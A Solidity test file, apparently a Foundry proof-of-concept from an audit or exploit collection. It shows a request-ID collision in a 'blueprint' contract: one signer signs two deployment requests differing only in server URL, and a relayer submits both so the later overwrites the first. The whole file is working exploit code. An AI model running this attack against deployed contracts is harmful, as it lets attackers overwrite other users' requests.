// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        bytes32 pid = bytes32(uint256(0x123456));
        string memory base64Proposal = "proposal";
        string memory serverURL1 = "https://server1.example";
        string memory serverURL2 = "https://server2.example";

        bytes32 digest1 = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL1);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, digest1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);

        bytes32 digest2 = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL2);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, digest2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, base64Proposal, serverURL1, sig1);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, base64Proposal, serverURL2, sig2);
        vm.stopPrank();

        assertEq(req1, req2, "request IDs should collide");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), req1, "latest request overwritten");
    }
}
